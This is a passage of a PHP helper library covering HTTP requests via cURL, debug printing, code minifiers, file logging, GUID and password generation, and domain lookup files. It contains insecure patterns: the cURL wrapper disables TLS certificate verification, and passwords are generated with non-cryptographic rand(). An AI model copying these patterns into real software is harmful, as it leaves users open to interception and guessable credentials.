		if ($key == 'method' && !empty($value) && is_string($value)) { $method = $value; }
		if ($key == 'token' && !empty($value) && is_string($value)) { $token = $value; }
		if ($key == 'contentType') { $contentType = $value; } // CAN BE EMPTY! (FOR POST)
		if ($key == 'request' && !empty($value)) { $req = $value; }
	}
	
	if (empty($url)) { $res['error'] = 'no URL'; return $res; }
	
	$ip = '';
	if (isset($_SERVER['HTTP_X_REAL_IP'])) { $ip = $_SERVER['HTTP_X_REAL_IP']; }
	if (empty($ip)) { $ip = $_SERVER['REMOTE_ADDR']; }
	
	if (!empty($req)) { 
		if (is_array($req) || is_object($req)) {
			if (!isset($params['notrace'])) {
				$req['OR_REAL_IP'] = $ip;
			}
			$data_string = http_build_query($req);
		}
		if (is_string($req)) {
			$data_string = $req;
		}
	}
	
	$contentlength = mb_strlen($data_string, 'UTF-8');
	ob_start('ob_gzhandler');
	ob_implicit_flush(0); 
	echo $data_string;
	$contentlength = ob_get_length(); 
	ob_end_clean();
	
	$headers = array();
	if (!empty($contentType) && is_string($contentType)) { $headers = array('Content-Type: ' . $contentType); }
	if (!empty($token)) { array_push($headers, 'Authorization: Bearer ' . $token); }
	//if (!empty($data_string)) {  }
	if (!isset($params['notrace'])) {
		if (isset($_SERVER['HTTP_USER_AGENT'])) { array_push($headers, 'User-Agent: ' . $_SERVER['HTTP_USER_AGENT'] . '\r\n'); }
		if (isset($_SERVER['HTTP_REFERER'])) { array_push($headers, 'Referer: ' . $_SERVER['HTTP_REFERER'] . '\r\n'); } 
	}
	$ch = curl_init();
	curl_setopt($ch, CURLOPT_URL, $url);
	curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $method);
	if (!empty($data_string) && $method == 'POST') {
		curl_setopt($ch, CURLOPT_POST, 1);
		curl_setopt($ch, CURLOPT_POSTFIELDS, $data_string); 
		array_push($headers, 'Content-Length: ' . $contentlength);
	}
	curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, true);
	curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
	curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
	$data = curl_exec($ch);
	
	$res['content'] = onrCurlGetContent($data);
	if (is_string($res['content']) && $json = json_decode($res['content'], true)) { $res['content'] = $json; }
	$headers = onrCurlGetHeaders($data);
	
	$code = 0;
	if ($res['headers']) { $code = substr($headers, 9, 3); }
	$ha = array();
	if (is_string($headers) && !empty($headers)) {
		$ha = explode(' ', $headers);
	}
	if (isset($ha[1])) { $code = (int)$ha[1]; }
	
	$res['headers'] = onrParseHeaders($headers);
	$res['headers']['status'] = (int)$code;
	$res['headers']['count'] = $params['count'];
	curl_close($ch);
	
	if ($res['headers']['status'] == 302 && isset($res['headers']['location']) && is_string($res['headers']['location']) && strpos($res['headers']['location'], 'http') === 0) {
		$params['count'] = $params['count'] + 1;
		$params['url'] = $res['headers']['location'];
		$params['method'] = 'POST';
		unset($params['request']['id']);
		unset($params['request']['data']);
		$res = onrCurl($params);
	}
	$res['request'] = $req;
	return $res;		
}// onrCurl



function onrTimeZoneList($params=array()) {
	$res = array();
	$timezone_identifiers = DateTimeZone::listIdentifiers();
	
	foreach ($timezone_identifiers as $key => $val) {
		$name = $val;
		$a = explode('/', $val);
		if (isset($a[1]) && !empty($a[1])) { $name = $a[1]; }
		if (isset($a[1]) && !empty($a[1]) && isset($a[2]) && !empty($a[2])) { $name = $a[1] . ' - ' . $a[2]; }
		$name = str_replace('_', ' ', $name);
		$res[$val] = $name;
	} 
	asort($res);
	return $res;
}// onrTimeZoneList



function onrIsID($s='', $c=16) {
	if (!is_string($s) || onrEmpty($s)) { return false; }
	if (preg_match('/[a-z0-9]+/i', $s) && strpos(' ', $s) === false && mb_strlen($s, 'utf-8') > 30) { return true; }
	if (preg_match('/[a-z0-9]+/i', $s) && strpos(' ', $s) === false && mb_strlen($s, 'utf-8') == onrUniqID($c)) { return true; }
	return false;
}



function onrAbsoluteUrl($str='', $params=array(), $to=false, $relative=false) {
	if (empty($str) || !is_string($str)) { return $str; }
	if (!is_array($params)) { $params = array(); }
	if (!isset($params['url']) && function_exists('onrUrl') || isset($params['url']) && !isset($params['url']['main']) && function_exists('onrUrl')) { 
		$params['url'] = onrUrl(); 
	}
	if (isset($params['url']) && is_array($params['url']) && isset($params['url']['main']) && !empty($params['url']['main']) && is_string($params['url']['main'])) {
		$r = '[~URL~]';
		if (isset($params['replaces']) && is_array($params['replaces']) && isset($params['replaces']['url']) && !empty($params['replaces']['url']) && is_string($params['replaces']['url'])) {
			$r = $params['replaces']['url'];
		}
		if (strpos($str, $params['url']['main']) !== false || strpos($str, $r) !== false) {
			if ($to) {
				if ($relative) { $str = str_replace($params['url']['main'], '', $str); } else { $str = str_replace($params['url']['main'], $r, $str); }
			} else {
				if ($relative) { $str = str_replace($r, '', $str); } else { $str = str_replace($r, $params['url']['main'], $str); }
			}
		}
	}
	$str = html_entity_decode($str, ENT_QUOTES | ENT_HTML5, 'UTF-8');
	return $str;
}// onrAbsoluteUrl


function relativePath($file='') {
	if (!empty($file) && is_string($file)) {
		$file = onrTrim($file);
		if (strpos($file, 'http://') === 0 || strpos($file, 'https://') === 0) {
			$url = onrUrl();
			return str_replace($url['main'], '', $file);
		} else {
			return $file;
		}
	}
	return '';
}// relativePath



function onrPrint($array=array(), $depth=0) {
	$res = '';
	if (is_object($array)) { $array = onrObjToArray($array); }
	if (!is_array($array)) { $array = array($array); }
	$depth = $depth + 1;
		foreach ($array as $k => $v) {
			$keyColor = '#415876';
			if (is_int($k)) { $keyColor = '#9944ca'; }
			if (is_array($v)) {
				if (empty($v)) {
					$res .= '<li style="display:block;padding:6px 0;"><strong style="font-weight:bold;color:
' . $keyColor . ';">'.$k.'</strong>: <em style="font-style:italic;color:#516a8a">empty(array)</em></li>';
				} else {
					$res .= '<li style="display:block;padding:6px 0;"><strong style="font-weight:bold;cursor:pointer;color:
' . $keyColor . ';" tabindex="-1" onclick="or_open_array(this)"><span style="font-weight:bold;border-bottom:' . $keyColor . ' 1px dotted;">' . $k . '</span>: <i style="color:#00ACED;font-family:Arial,Tahoma,Helvetica,Verdana;font-size:14px;font-style:normal;position:relative;top:1px">&#9658;</i></strong>'.onrPrint($v, $depth).'</li>';
				}
			} else {
				if (is_string($v)) {
					if (empty($v)) {
						$v = '<em style="font-style:italic;color:#516a8a">empty(string)</em>';
					} else {
						$v = htmlspecialchars($v, ENT_QUOTES, 'UTF-8');
						$v = str_replace('&amp;', '&', $v);
					}
				} else {
					if ($v === true) { $v = '<strong style="font-weight:bold;color:#0000FF;">true</strong>'; }
					if ($v === false) { $v = '<strong style="font-weight:bold;color:#0000FF;">false</strong>'; }
					if (is_null($v)) { $v = '<strong style="font-weight:bold;color:#0000FF;">null</strong>'; }
					if (is_float($v) || is_int($v)) { $v = '<em style="font-style:normal;font-weight:500;color:#DD0000;">' . $v . '</em>'; }
				}
				$res .= '<li style="display:block;padding:6px 0;"><strong style="font-weight:bold;color:
' . $keyColor . ';">'.$k.'</strong>: ' . $v . '</li>';
			}
		}
	$border = '';
	$JSscript = '';
	$display = 'display:none;';
	$attr = ' data-display="none"';
	$class = '';
	$marginLeft = 0;
	$marginTop = 18;
	$overflow = 'overflow:auto;';
	if ($depth == 1) { $display = 'display:block;'; $attr = ' data-display="block"'; $class = ' class="or-list-array"'; }
	if ($depth == 1) { 
		$JSscript .= '<script>';
		$JSscript .= 'function or_open_array(e) {';
		$JSscript .= 'var btn = e.childNodes[2];';
		$JSscript .= 'var child = e.parentNode.childNodes[1];';
		$JSscript .= 'var display = child.getAttribute("data-display");';
		$JSscript .= 'if (display == "none") { child.setAttribute("data-display", "block"); child.style.display="block"; btn.innerHTML = "&#9660;"; btn.style.color = "#65BC54"; }';
		$JSscript .= 'else { child.setAttribute("data-display", "none"); child.style.display="none"; btn.innerHTML = "&#9658;"; btn.style.color = "#00ACED"; }';
		$JSscript .= '';
		$JSscript .= '}';
		$JSscript .= '</script><style>.or-list-array{padding:6px 18px;border:#dde2ee 1px solid;border-radius:6px;background:#fff;margin:12px;margin-right:0;}.or-list-array ul{padding:6px}.or-list-array ul{padding-right:0;}.or-list-array ul li ul{padding:0 0 0 6px;}.or-list-array strong{outline:none}.or-list-array strong span:hover{color:#000!important;border-color:#000!important}</style>';
	} else {
		$marginLeft = 12;
		$marginTop = 0;
		$overflow = '';
	}
	if (!empty($res)) { $res = '<ul'.$class.' style="'.$display.'margin:0;margin-left:'.$marginLeft.'px;margin-top:'.$marginTop.'px;margin-bottom:'.$marginTop.'px;font-size:14px;font-family:Menlo,Monaco,Consolas,\'Courier New\',Courier,monospace;'.$border.'word-wrap:break-word;word-break:break-all;'.$overflow.'"'.$attr.'>'.$res.'</ul>'.$JSscript; }

	return $res;
}// onrPrint



function onrPR($array=array()) {
	echo '<pre>';  print_r($array); echo '</pre>';
}// onrPR



function onrTabulationSpace($depth=0) {
	$res = '';
	if ((int)$depth > 0) {
		for ($i = 1; $i <= $depth; $i++) {
			$res .= "\t";
		}
	}
	return $res;
}// onrTabulationSpace



function onrSvgIcon($image='', $conf=array(), $fill='', $tag='span', $class='icon', $attr='', $width=0, $height=0) {
	$width = (int)$width;
	$height = (int)$height;
	if (!empty($conf) && is_array($conf) && isset($conf['svg']) && !empty($conf['svg']) && is_string($conf['svg']) && onrExt($image) == 'svg') {
		if (is_string($image) && strpos($image, 'http') !== 0) {
			$image = $conf['svg'] . $image;
		}
	}
	if (!is_string($fill)) { $fill = false; }
	if (!is_string($tag) || empty($tag)) { $tag = 'span'; }
	if (!is_string($class)) { $class = ''; }
	if (!is_string($attr)) { $attr = ''; }
	$path = $image;
	if (!empty($image) && is_string($image)) {
		$image = html_entity_decode($image, ENT_QUOTES | ENT_HTML5, 'UTF-8');
		if (onrExt($image) == 'svg') {
			if (strpos($image, '?') !== false) {
				$a = explode('?', $image);
				if ($a[0]) { $image = $a[0]; }
			}
			try {
				$image = file_get_contents($image);
			} catch (Exception $e) {
				return '';
			}
			if (!empty($image)) {
				$image = str_replace('<?', '<!--', $image);
				$image = str_replace('?>', '-->', $image);
				$image = preg_replace_callback('|<!--(.+)-->|iU', function($matches){
					return '';
				}, $image, -1, $count);
				$image = preg_replace_callback('|<!DOCTYPE(.+)>|iU', function($matches){
					return '';
				}, $image, -1, $count);
				$image = preg_replace_callback('|style=(.+)"|iU', function($matches){
					return '';
				}, $image, -1, $count);
				/*
				$image = preg_replace_callback('|width=(.+)"|iU', function($matches){
					return '';
				}, $image, -1, $count);
				*/
				/*
				$image = preg_replace_callback('|height=(.+)"|iU', function($matches){
					return '';
				}, $image, -1, $count);
				*/
				$image = preg_replace_callback('|id=(.+)"|iU', function($matches){
					return '';
				}, $image, -1, $count);
				if (!empty($fill) && strpos($image, 'fill="') !== false) {
					$image = preg_replace_callback('|fill="(.+)"|iU', function($matches){ 
						return 'fill="[~FL~]"'; 
					}, $image, -1, $count);
					$image = str_replace('fill="[~FL~]"', 'fill="' . $fill . '"', $image);
				}
				if (!empty($fill) && strpos($image, 'fill="') === false) {
					$image = str_replace('path', 'path fill="'.$fill.'"', $image);
				}
				if (!empty($width)) {
					$h = '';
					if (empty($height)) {
						$imSize = onrGetImageSize($path, $width);
						if ($imSize['height']) { $height = $imSize['height']; }
					}
					if (strpos($image, 'width="') !== false) {
						$image = preg_replace_callback('|width="(.+)"|iU', function($matches){
							return 'width="[~WDH~]"';
						}, $image, -1, $count);
						$image = str_replace('width="[~WDH~]"', 'width="' . $width . 'px"', $image);
					}
					if (!empty($height)) {
						if (strpos($image, 'height="') !== false) {
							$image = preg_replace_callback('|height="(.+)"|iU', function($matches){
								return 'height="[~HGH~]"';
							}, $image, -1, $count);
							$image = str_replace('height="[~HGH~]"', 'height="' . $height . 'px"', $image);
						}
						$h = ' height:' . $height . 'px;';
					}
					//$image = preg_replace_callback('|<svg style="(.+)"|iU', function($matches){ return '<svg'; }, $image, -1, $count);
					$image = str_replace('<svg', '<svg style="width:' . $width . 'px;' . $h . '"', $image);
				}
				if (!empty($attr) && is_string($attr)) { $attr = ' ' . $attr; }
				if (!empty($class)) { $class = ' class="' .$class. '"'; }
				if (!empty($image)) { $image = '<' . $tag . $class . $attr .'>' . $image . '</' . $tag . '>'; }
			} else {
				$image = '';
			}
		}
	} else { $image = ''; }			
	return $image;	
}// onrSvg



function onrArrayToString($array=array(), $req=false, $depth=0) {
	$res = '';
	$c = $depth + 1;
	if (is_object($array)) { $array = onrObjToArray($array); }
	if (!is_array($array)) { $res = $array . MY_PHP_EOL; }
	if (!empty($array) && is_array($array)) {
		foreach($array as $k => $v) {
			if (is_array($v)) {
				$res .= onrTabulationSpace($depth) . ' + ' . $k . ':' . MY_PHP_EOL . onrArrayToString($v, true, $c);
			} else {
			   if ($req === true) { $res .= onrTabulationSpace($depth) . ' > ' . $k . ': ' . $v . MY_PHP_EOL; } else { $res .= ' > ' . $k . ': ' . $v . MY_PHP_EOL; }
			}	 
		}
	}
	return $res;
}// onrArrayToString



function onrLog($array=array(), $dir='') {
	if (empty($array)) { $array = array('empty'); }
	if (isset($array['link']) && !empty($array['link']) && is_object($array['link'])) { $array['link'] = 'connecting to the database'; }
	if (is_object($array)) { $array = onrObjToArray($array); }
	if (!is_array($array)) { $array = array($array); }
	$data = onrArrayToString($array); 
	$log_file = 'Log.txt';
	if (!empty($dir) && is_dir($dir)) { $log_file = $dir . OR_DIRECTORY_SEPARATOR . $log_file; }
	if (!empty($data)) {
		$data = $data.' - '.date('d.m.Y H:i:s');
		if (file_exists($log_file)) { 
			$data = MY_PHP_EOL . '------------------------------' . MY_PHP_EOL . $data;
			$file_create = fopen($log_file, "a+");
			flock ($file_create,LOCK_EX);
			fputs($file_create, $data);
			flock ($file_create,LOCK_UN);
			fclose ($file_create);
		} else {
			$file_create = fopen($log_file, "w");
			fwrite($file_create, $data);
			fclose ($file_create);		
		}	
	}
	return $data;
}// onrLog



class GuidGenerator {
    public static function create()
    {
        if (function_exists('com_create_guid')) {
            $guid = trim(com_create_guid(), '{}');
        } else {
            $guid = sprintf(
                '%04X%04X-%04X-%04X-%04X-%04X%04X%04X',
                mt_rand(0, 65535),
                mt_rand(0, 65535),
                mt_rand(0, 65535),
                mt_rand(16384, 20479),
                mt_rand(32768, 49151),
                mt_rand(0, 65535),
                mt_rand(0, 65535),
                mt_rand(0, 65535)
            );
        }

        return $guid;
    }
} // GuidGenerator::create();



function onrPassGen($max=6) {
    if ((int)$max <= 0) { $max = 6; }
    $chars = 'qazxswedcvfrtgbnhyujmkiolp1234567890QAZXSWEDCVFRTGBNHYUJMKIOLP';
    $size = strlen($chars) - 1;
    $password = '';
    while($max--) {
        $password .= $chars[rand(0,$size)];
    }
    if (empty($password)) { $password = time(); }
    return $password;
}// onrPassGen



function onrRemoveComments($content='') {
    if (empty($content) || !is_string($content)) { return ''; }
	if (strpos($content, '//') === false) { return $content; }
	$res = '';
	$a = explode(MY_PHP_EOL, $content);
	$c = 0;
	foreach ($a as $i => $s) {
	    if (!empty($s)) {
	        if (strpos($content, '//') !== false) {
	            $b = explode('//', $s);
	            if (isset($b[0])) { $s = $b[0]; }
	        }
	        $n = MY_PHP_EOL;
	        if ($c == 0) { $n = ''; }
	        $res .= $n . $s;
	        $c++;
	    }
	}
	return $res;
}// onrRemoveComments



function or_min_css($css) {
    $css = preg_replace('!/\*[^*]*\*+([^/][^*]*\*+)*/!', '', $css);
    $css = str_replace("\t", '', $css);
    $css = str_replace("   ", '', $css);
	$css = preg_replace('|[\r\n]+|', '',  $css); 
    $css = preg_replace('|[\n]+|', '',  $css);		
    $css = preg_replace('| +|', ' ',  $css);
    $css = preg_replace('/[\s]{2,}/', ' ', $css);	
    $css = preg_replace('/\s/', ' ', $css);
	
    $css = str_replace('; ', ';', $css);
    $css = str_replace(': ', ':', $css);
    $css = str_replace(', ', ',', $css);
    $css = str_replace('} ', '}', $css);
    $css = str_replace(' }', '}', $css);
    $css = str_replace('{ ', '{', $css);
    $css = str_replace(' {', '{', $css);
    $css = str_replace(';}', '}', $css);
return $css;	
}// or_min_css



function or_min_js($js) {
    $js = onrRemoveComments($js);
	$js = preg_replace('!/\*[^*]*\*+([^/][^*]*\*+)*/!', '', $js);
	$js = str_replace("\t", '', $js);
	$js = str_replace("   ", '', $js);
	$js = preg_replace('|[\r\n]+|', '',  $js); 
    $js = preg_replace('|[\n]+|', '',  $js);		
	$js = preg_replace('| +|', ' ',  $js);
	$js = preg_replace('/[\s]{2,}/', ' ', $js);	
	$js = preg_replace('/\s/', ' ', $js);
	
	$js = str_replace(array('= " ', '=" '), '="&#160;', $js);
	$js = str_replace(array('" ', ' "'), '"', $js);
	$js = str_replace('="&#160;', '=" ', $js);
	
	$js = str_replace('; ', ';', $js);
	$js = str_replace(': ', ':', $js);
	$js = str_replace(', ', ',', $js);
    $js = str_replace('} ', '}', $js);
	$js = str_replace('{ ', '{', $js);
	$js = str_replace(' }', '}', $js);
	$js = str_replace(' {', '{', $js);
	$js = str_replace('{ ', '{', $js);
	$js = str_replace('( ', '(', $js);
	$js = str_replace(' (', '(', $js);
	$js = str_replace(') ', ')', $js);
	$js = str_replace(' )', ')', $js);
	$js = str_replace('+ ', '+', $js);
	$js = str_replace(' +', '+', $js);
	$js = str_replace('- ', '-', $js);
	$js = str_replace(' -', '-', $js);
	$js = str_replace(' *', '*', $js);
	$js = str_replace('* ', '*', $js);
	$js = str_replace('/ ', '/', $js);
	$js = str_replace(' /', '/', $js);
	$js = str_replace(' >', '>', $js);
	$js = str_replace('> ', '>', $js);
	$js = str_replace(' <', '<', $js);
	$js = str_replace('< ', '<', $js);
	$js = str_replace('= ', '=', $js);
	$js = str_replace(' =', '=', $js);
	$js = str_replace('if ', 'if', $js);
	$js = str_replace(' if', 'if', $js);
	$js = str_replace('for ', 'for', $js);
	$js = str_replace(' for', 'for', $js);
	$js = str_replace('|| ', '||', $js);
	$js = str_replace(' ||', '||', $js);
	$js = str_replace('&& ', '&&', $js);
	$js = str_replace(' &&', '&&', $js);
	$js = str_replace('"/> ', '" />', $js);
    return $js;	
}// or_min_js



// html
function or_min_html($html) {
    $html = html_entity_decode($html, ENT_QUOTES | ENT_HTML5, 'UTF-8');
    $html = preg_replace('|[\r\n]+|', '', $html); 
    $html = preg_replace('|[\n]+|', '', $html);		
    $html = preg_replace('| +|', ' ', $html);
    $html = preg_replace('/[\s]{2,}/', ' ', $html);	
    $html = preg_replace('/\s/', ' ', $html);
    $html = str_replace("   ", '', $html);
    $html = str_replace('class=" ', 'class="', $html);
    $html = preg_replace("/\>(\\x20|\t|\r|\n)+\</", "><", $html);
    //$html = str_replace(' <', '<', $html);
    //$html = str_replace('< ', '<', $html);
    //$html = str_replace(' >', '>', $html);
    //$html = str_replace('> ', '>', $html);
    //$html = str_replace('"/> ', '" />', $html);
    $html = preg_replace_callback('|<script>(.+)</script>|iU', function($matches){
    	return '<script>'.or_min_js($matches[1]).'</script>';
    }, $html,-1,$count);
    $html = preg_replace_callback('|<style>(.+)</style>|iU', function($matches){
    	return '<style>'.or_min_css($matches[1]).'</style>';
    }, $html,-1,$count);
    
    return $html;
}// or_min_html



function onrCodeCompress($content='', $ext='html') {
	if (empty($content) || !is_string($content)) { return ''; }
	if ($ext == 'css') { $content = or_min_css($content); }
	if ($ext == 'js') { $content = or_min_js($content); }
	if ($ext == 'html') { $content = or_min_html($content); }
	return $content;
}// onrCodeCompress



function onrCreateFileCode($file='', $content='', $compress=false) {
	$res = false;
	if (empty($file)) { return false; }
	if (is_array($content)) { $content = json_encode($content, JSON_UNESCAPED_SLASHES); }
	$ext = onrExt($file);
	if ($compress) {
	    $content = onrCodeCompress($content, $ext);
	} else {
		//$content = html_entity_decode($html, ENT_QUOTES, 'UTF-8');
	}
	$create = fopen($file, "w");
	fwrite($create, $content);
	fclose ($create);
	if (file_exists($file)) { chmod($file, 0644); return true; }
	return $res;
}// onrCreateFileCode



function onrQuery($searchValue='') {
	$searchQuery = null;
	if (!empty($searchValue) && is_string($searchValue) && mb_strlen($searchValue, 'UTF-8') > 2) {
		$searchValue = onrTrim($searchValue);
		$searchValue = mb_strtolower($searchValue, 'UTF-8');
		$searchValue = str_replace('ё', 'е', $searchValue);
		$searchQuery = onrToArray($searchValue, ' ');
	}
	return $searchQuery;
}// onrQuery



function onrSearch($query='', $item=array(), $conf=array()) { //ag_log($item);
	if (empty($query) && isset($_GET['search'])) { $query = $_GET['search']; }
	if (onrEmpty($query)) { return true; }
	if (empty($item) || !is_array($item)) { return false; }
	
	if (isset($item['domain']) && !empty($item['domain']) && is_string($item['domain'])) {
		if (strpos($item['domain'], 'xn--') !== false) {
			$d = idn_to_utf8($item['domain']);
			$item['domain'] = $item['domain'] . ' (' . $d . ')'; // search by domain
		}
	}
		
	if (!is_array($query)) {
		$a = onrQuery($query);
	} else {
		$a = $query;
	}
	if (empty($a) || !is_array($a)) { return false; }
	
	//if (isset($item['client'])) { unset($item['client']); }
    if (isset($item['author'])) { unset($item['author']); }
    if (isset($item['editor'])) { unset($item['editor']); }
    if (isset($item['client']) && isset($item['client']['author'])) { unset($item['client']['author']); }
    if (isset($item['client']) && isset($item['client']['editor'])) { unset($item['client']['editor']); }
    
	if (isset($item['change'])) { unset($item['change']); }
	if (isset($item['changed'])) { unset($item['changed']); }
	
	if (isset($item['create']) && (int)$item['create'] > 0) {
		$item['create'] = date('d.m.Y H:i:s', $item['create']);
	}
	if (isset($item['created']) && (int)$item['created'] > 0) {
		$item['created'] = date('d.m.Y H:i:s', $item['created']);
	}
	
	if (isset($conf['searchBy']) && !empty($conf['searchBy']) && is_array($conf['searchBy'])) {
		$itm = array();
		foreach($conf['searchBy'] as $i => $key) {
			if (isset($item[$key])) {
				$itm[$key] = $item[$key];
			}
		}
		$item = $itm;
	}
	
	$text = onrToString($item); //ag_log($text);
	$text = mb_strtolower($text, 'UTF-8');
	$text = str_replace('ё', 'е', $text);
	foreach ($a as $i => $v) {
		if (!empty($v) && mb_strlen($v, 'UTF-8') > 2) {
			if (strpos($text, $v) !== false) { return true; }
		}
	}
	return false;
}// onrSearch



function onrItemPeriod($period='', $item=array()) {
	if (onrEmpty($period) || !is_string($period)) { return false; }
	if (empty($item) || !is_array($item)) { return false; }
	$create = 0;
	if (isset($item['create']) && (int)$item['create'] > 0) { $create = (int)$item['create']; }
	if (empty($create) && isset($item['created']) && (int)$item['created'] > 0) { $create = (int)$item['created']; }
	if (empty($create)) { return false; }
	$dates = onrDatesPeriod($period);
	$date = date('Y-m-d', $create);
	if (in_array($date, $dates)) { return true; }
	return false;
}// onrItemPeriod



function onrItemBeforeDate($date='', $item=array()) {
	if (onrEmpty($date) || !is_string($date)) { return false; }
	$date = onrTrim($date);
	if (!onrCheckDate($date)) { return false; }
	$date = $date . ' 00:00:00';
	if (empty($item) || !is_array($item)) { return false; }
	$create = 0;
	if (isset($item['create']) && (int)$item['create'] > 0) { $create = (int)$item['create']; }
	if (empty($create) && isset($item['created']) && (int)$item['created'] > 0) { $create = (int)$item['created']; }
	if (empty($create)) { return false; }
	$date = strtotime($date);
	if ($date > $create) { return true; }
    return false;
}// onrItemBeforeDate



function onrItemAfterDate($date='', $item=array()) {
	if (onrEmpty($date) || !is_string($date)) { return false; }
	$date = onrTrim($date);
	if (!onrCheckDate($date)) { return false; }
	$date = $date . ' 23:59:59';
	if (empty($item) || !is_array($item)) { return false; }
	$create = 0;
	if (isset($item['create']) && (int)$item['create'] > 0) { $create = (int)$item['create']; }
	if (empty($create) && isset($item['created']) && (int)$item['created'] > 0) { $create = (int)$item['created']; }
	if (empty($create)) { return false; }
	$date = strtotime($date);
	if ($date < $create) { return true; }
	return false;
}// onrItemAfterDate



function onrFilter($filter=array(), $item=array(), $conf=array()) { //ag_log($item);
	if (empty($filter) || !is_array($filter)) { return false; }
	if (empty($item) || !is_array($item)) { return false; }
	
	$f = 0;
	foreach($filter as $name => $value) {
	    
		if (is_array($value)) {
			if (isset($item[$name]) && is_array($item[$name])) { 
				if (onrFilter($value, $item[$name], $conf)) { $f++; } 
			}
		} else {
		    if (isset($item[$name])) {
    		    if (is_array($item[$name])) {
    		        if (!is_array($value) && in_array($value, $item[$name])) { $f++; }
    		        else if ($item[$name] == $value)  { $f++; }
    		    } else {
                    if ($item[$name] == $value) { $f++; }
    		    }
		    }
		    if ($name == 'period' && onrItemPeriod($value, $item)) { $f++; }
		    if ($name == 'before' && onrItemBeforeDate($value, $item)) { $f++; }
		    if ($name == 'after' && onrItemAfterDate($value, $item)) { $f++; }
		}
		
	}

	if ($f >= count($filter)) { return true; }
	
	return false;
}// onrFilter



function htmlContent($html='', $conf=array()) {
	$html = html_entity_decode($html, ENT_QUOTES | ENT_HTML5, 'UTF-8');
	$html = str_replace('<table', '<div class="move-table"><table', $html);
	$html = str_replace('</table>', '</table></div>', $html);
	$html = str_replace('<p></p>', '<p class="br">&#160;</p>', $html);
	$html = str_replace('table border="1"', 'table', $html);
	//ag_log($conf);
	$html = onrDisplayStr($html, $conf, false);
	return $html;
}// htmlContent



function pagebreakPart($content='', $part=1, $conf=array(), $any=false) {
	$res = '';
	if (empty($content)) { return $res; }
	if (strpos($content, '<') === false) { $content = htmlContent($content, $conf); }
	$part = (int)$part;
	if (empty($part)) { $part = 1; }
	$separator = '<!-- pagebreak -->';
	if (isset($conf['pagebreak']) && !empty($conf['pagebreak']) && is_string($conf['pagebreak'])) { $separator = $conf['pagebreak']; }
	if (!$any && strpos($content, $separator) === false) { return $res; }
	$a = explode($separator, $content);
	$part = $part - 1;
	if ($part < 0) { $part = 0; }
	if (isset($a[$part])) {
		$res = strip_tags($a[$part]);
	}
	return $res;
}// pagebreakPart



function onrDisplayContent($content='', $params=array()) {
	if (onrEmpty($content) || !onrIsString($content)) { return ''; }
	$content = (string)$content;
	$url = '[~URL~]';
	if (is_array($params) && isset($params['replaces']) && is_array($params['replaces'])) {
		if (isset($params['replaces']['url']) && is_string($params['replaces']['url'])) {
			$url = $params['replaces']['url'];
		}
	}
	//$content = html_entity_decode($content, ENT_QUOTES, 'UTF-8');
	$content = str_replace('../', $url, $content);
	$content = htmlContent($content, $params);
	$content = str_replace(' />', '>', $content);
	return $content;
}// onrDisplayContent



function ag_log($data=array(), $file='', $params=array()) {
	if (empty($file) || !empty($file) && !is_string($file)) { $file = 'log.txt'; }
	if (!is_array($params)) { $params = array(); }
	$time = true;
	$add = true;
	if (isset($params['time'])) { $time = $params['time']; }
	if (isset($params['add'])) { $add = $params['add']; }
	if (is_array($data) || is_object($data)) { 
		$data = json_encode($data, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE | JSON_PRETTY_PRINT); 
	} else {
		if (empty($data)) {
			if ($data === 0) { $data = '0 (int)'; }
			else if ($data === false) { $data = 'FALSE (bool)'; }
			else if ($data === null) { $data = 'NULL (bool)'; }
			else { $data = 'EMPTY'; }
		} else {
			if ($data === true) { $data = 'TRUE (bool)'; }
		}
	}
	$content = '';
	if (file_exists($file)) {
		if ($add) {
			if ($time) { 
				$content = MY_PHP_EOL . '---------------------------------------------' . MY_PHP_EOL . $data . MY_PHP_EOL . ' - ' . date('d.m.Y H:i:s'); 
			} else {
				$content = MY_PHP_EOL . $data . MY_PHP_EOL;
			}
			$create = fopen($file, "a+");
			flock ($create, LOCK_EX);
			fputs($create, $content);
			flock ($create,LOCK_UN);
			fclose ($create);
		} else {
			if ($time) { 
				$content = $data . MY_PHP_EOL . ' - ' . date('d.m.Y H:i:s');
			} else {
				$content = $data;
			}
			$create = fopen($file, "w");
			fwrite($create, $content);
			fclose ($create);
		}
	} else {
		if ($time) { 
			$content = $data . MY_PHP_EOL . ' - ' . date('d.m.Y H:i:s');
		} else {
			$content = $data;
		}
		$create = fopen($file, "w");
		fwrite($create, $content);
		fclose ($create);
	}
	if (file_exists($file)) { chmod($file, 0644); return true; }
	return false;
}// ag_log



/* domains */



function onrNewDomain($domain='', $orderID='', $data=array(), $conf=array(), $delete=false) {
	if (empty($domain) || !is_string($domain)) { return false; }
	if (empty($orderID) || !is_string($orderID)) { $orderID = microtime(); }
	$domainsDir = 'domains';
	if (isset($conf['domains']) && !empty($conf['domains']) && is_string($conf['domains'])) {
		$domainsDir = $conf['domains'];
	}
	$domainsDir = OR_SYS_DIR . OR_DIRECTORY_SEPARATOR . $domainsDir;
	if (!is_dir($domainsDir)) { onrCreateDir($domainsDir, true); }

	$dSep = '+&+';
	$domainFileName = onrCryptName($domain . $dSep . $orderID);
	$domainFileName = $domainsDir . OR_DIRECTORY_SEPARATOR . $domainFileName . '.json';
	if (!empty($delete)) {
		if (file_exists($domainFileName)) { 
			unlink($domainFileName); 
			return true;
		}
		return false;
	}
	//if (!isset($data['domain'])) { $data['domain'] = $domain; }
	$res = onrCreateFile($domainFileName, $data);
	return $res;
}



function onrFindDomain($domain='', $conf=array()) {
    if (empty($domain) || !is_string($domain)) { return false; }
    $domain = str_replace(array('http://','https://','www.'), '', $domain);
	if (strpos($domain, '/') !== false) {
		$a = onrToArray($domain, '/');
		if (isset($a[0])) { $domain = $a[0]; }
	}
	if (!empty($domain)) {
		$a = onrToArray($domain, '.');
		$z = array_pop($a);
		$c = count($a) - 1;
		if ($c < 0) { $c = 0; }
		$d = '';
		if (isset($a[$c])) { $d = $a[$c]; }
		if (!empty($d) && !empty($z)) { $domain = $d . '.' . $z; }
		//ag_log(array('z' => $z, 'a' => $a, 'c' => $c, 'd' => $d));
	}
	if (!empty($domain) && preg_match("/[а-я]/i", $domain)) { $domain = idn_to_ascii($domain); }
	if (empty($domain)) { return false; }
    $domainsDir = 'domains';
	if (isset($conf['domains']) && !empty($conf['domains']) && is_string($conf['domains'])) {
